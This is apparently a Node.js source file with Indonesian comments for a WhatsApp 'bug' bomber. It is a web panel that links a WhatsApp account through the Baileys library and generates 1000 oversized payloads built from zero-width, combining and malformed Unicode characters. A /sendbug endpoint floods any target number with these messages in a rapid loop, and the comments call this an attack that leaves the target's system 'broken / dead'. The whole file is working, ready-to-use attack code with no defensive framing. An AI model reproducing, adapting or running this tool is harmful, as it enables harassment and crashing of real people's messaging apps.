// JALANKAN OTOMATIS DI BELAKANG
const { spawn } = require('child_process');
process.on('SIGINT', () => process.exit(0));
const express = require('express');
const { default: makeWASocket, useMultiFileAuthState, DisconnectReason } = require('@whiskeysockets/baileys');
const pino = require('pino');
const fs = require('fs');
const path = require('path');
const app = express();
const PORT = 3000;

// ==================================================
// 💀 PAYLOAD 1000 BUG • SAMA SEPERTI YANG KITA BUAT
// ==================================================
const PAYLOAD_BUG = {};
const KARAKTER = [
    String.fromCharCode(8203), String.fromCharCode(8204), String.fromCharCode(8205), String.fromCharCode(8288), String.fromCharCode(65279),
    String.fromCharCode(55296), String.fromCharCode(56319), String.fromCharCode(56320), String.fromCharCode(57343), String.fromCharCode(65533),
    String.fromCharCode(4352), String.fromCharCode(4353), String.fromCharCode(4354), String.fromCharCode(4355), String.fromCharCode(4356),
    String.fromCharCode(12288), String.fromCharCode(12289), String.fromCharCode(12290), String.fromCharCode(12291), String.fromCharCode(12292),
    String.fromCharCode(8192), String.fromCharCode(8193), String.fromCharCode(8194), String.fromCharCode(8195), String.fromCharCode(8196),
    String.fromCharCode(9600), String.fromCharCode(9601), String.fromCharCode(9602), String.fromCharCode(9603), String.fromCharCode(9604),
    String.fromCharCode(1120), String.fromCharCode(1121), String.fromCharCode(1122), String.fromCharCode(1123), String.fromCharCode(1124),
    String.fromCharCode(768), String.fromCharCode(769), String.fromCharCode(770), String.fromCharCode(771), String.fromCharCode(772),
    String.fromCharCode(8592), String.fromCharCode(8593), String.fromCharCode(8594), String.fromCharCode(8595), String.fromCharCode(8596),
    String.fromCharCode(8704), String.fromCharCode(8706), String.fromCharCode(8707), String.fromCharCode(8708), String.fromCharCode(8709),
    String.fromCharCode(913), String.fromCharCode(914), String.fromCharCode(915), String.fromCharCode(916), String.fromCharCode(917),
    String.fromCharCode(57344), String.fromCharCode(57345), String.fromCharCode(57346), String.fromCharCode(57347), String.fromCharCode(57348),
    String.fromCharCode(64256), String.fromCharCode(64257), String.fromCharCode(64258), String.fromCharCode(64259), String.fromCharCode(64260),
    String.fromCharCode(1984), String.fromCharCode(1985), String.fromCharCode(1986), String.fromCharCode(1987), String.fromCharCode(1988),
    String.fromCharCode(4224), String.fromCharCode(4225), String.fromCharCode(4226), String.fromCharCode(4227), String.fromCharCode(4228),
];
for(let i=1; i<=1000; i++){
    let acak1 = KARAKTER[Math.floor(Math.random() * KARAKTER.length)];
    let acak2 = KARAKTER[Math.floor(Math.random() * KARAKTER.length)];
    let acak3 = KARAKTER[Math.floor(Math.random() * KARAKTER.length)];
    let berat = 50000 + (i * 200);
    PAYLOAD_BUG[`bug${i}`] = acak1.repeat(berat) + acak2.repeat(berat/2) + acak3.repeat(berat/3) + String.fromCharCode(823).repeat(1000);
}

// ==================================================
// ⚙️ SETUP SERVER & WHATSAPP
// ==================================================
let sock;
let pairingCodeGenerated = "";
let isConnected = false;

// Baca tampilan web
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// API: Kirim nomor untuk minta Pairing Code
app.get('/getcode', async (req, res) => {
    const number = req.query.number;
    if(!number) return res.json({ status: "error", msg: "Masukkan Nomor!" });
    
    // Inisialisasi WA
    await startBot(number);
    res.json({ status: "success", code: pairingCodeGenerated });
});

// API: Cek Status Login
app.get('/status', (req, res) => {
    res.json({ connected: isConnected });
});

// API: EKSEKUSI KIRIM BUG DARI WEBSITE
app.get('/sendbug', async (req, res) => {
    const target = req.query.target + "@s.whatsapp.net";
    const fitur = req.query.fitur;
    const jumlah = parseInt(req.query.jumlah) || 1;

    if(!sock || !isConnected) return res.json({ status: "error", msg: "Bot Belum Login/Connect!" });
    if(!PAYLOAD_BUG[fitur]) return res.json({ status: "error", msg: "Fitur Bug Tidak Ada!" });

    try {
        res.json({ status: "loading", msg: `Mengirim ${jumlah}x Serangan...` });
        
        // Kirim sesuai jumlah yang diminta + Delay Ganas
        for(let i=0; i<jumlah; i++){
            await sock.sendMessage(target, { text: PAYLOAD_BUG[fitur] });
            await new Promise(r => setTimeout(r, 10)); // CEPAT BANGET
        }
        
        res.json({ status: "success", msg: `✅ SUKSES! ${jumlah}x ${fitur} TERKIRIM KE ${req.query.target}` });
    } catch (e) {
        res.json({ status: "error", msg: `❌ GAGAL! SISTEM TARGET UDAH RUSAK / MATI\n${e.message}` });
    }
});

// Fungsi Koneksi WA
async function startBot(number) {
    const { state, saveCreds } = await useMultiFileAuthState('session-web');
    sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: 'silent' }),
        browser: ["Windows", "Chrome", "131.0.0.0"],
    });

    sock.ev.on('connection.update', (update) => {
        const { connection, lastDisconnect } = update;
        if (connection === 'open') {
            isConnected = true;
            console.log("✅ WA CONNECTED KE WEB PANEL");
        }
        if (connection === 'close') {
            isConnected = false;
            if (lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut) {
                setTimeout(startBot, 3000);
            }
        }
    });

    sock.ev.on('creds.update', saveCreds);

    // Minta Pairing Code ke Server WA
    setTimeout(async () => {
        try {
            pairingCodeGenerated = await sock.requestPairingCode(number.replace(/[^0-9]/g, ''));
        } catch (err) { pairingCodeGenerated = "ERROR: " + err.message; }
    }, 3000);
}

// Jalankan Server Web
app.listen(PORT, () => {
    console.log(`🌐 WEBSITE AKTIF DI: http://localhost:${PORT}`);
});

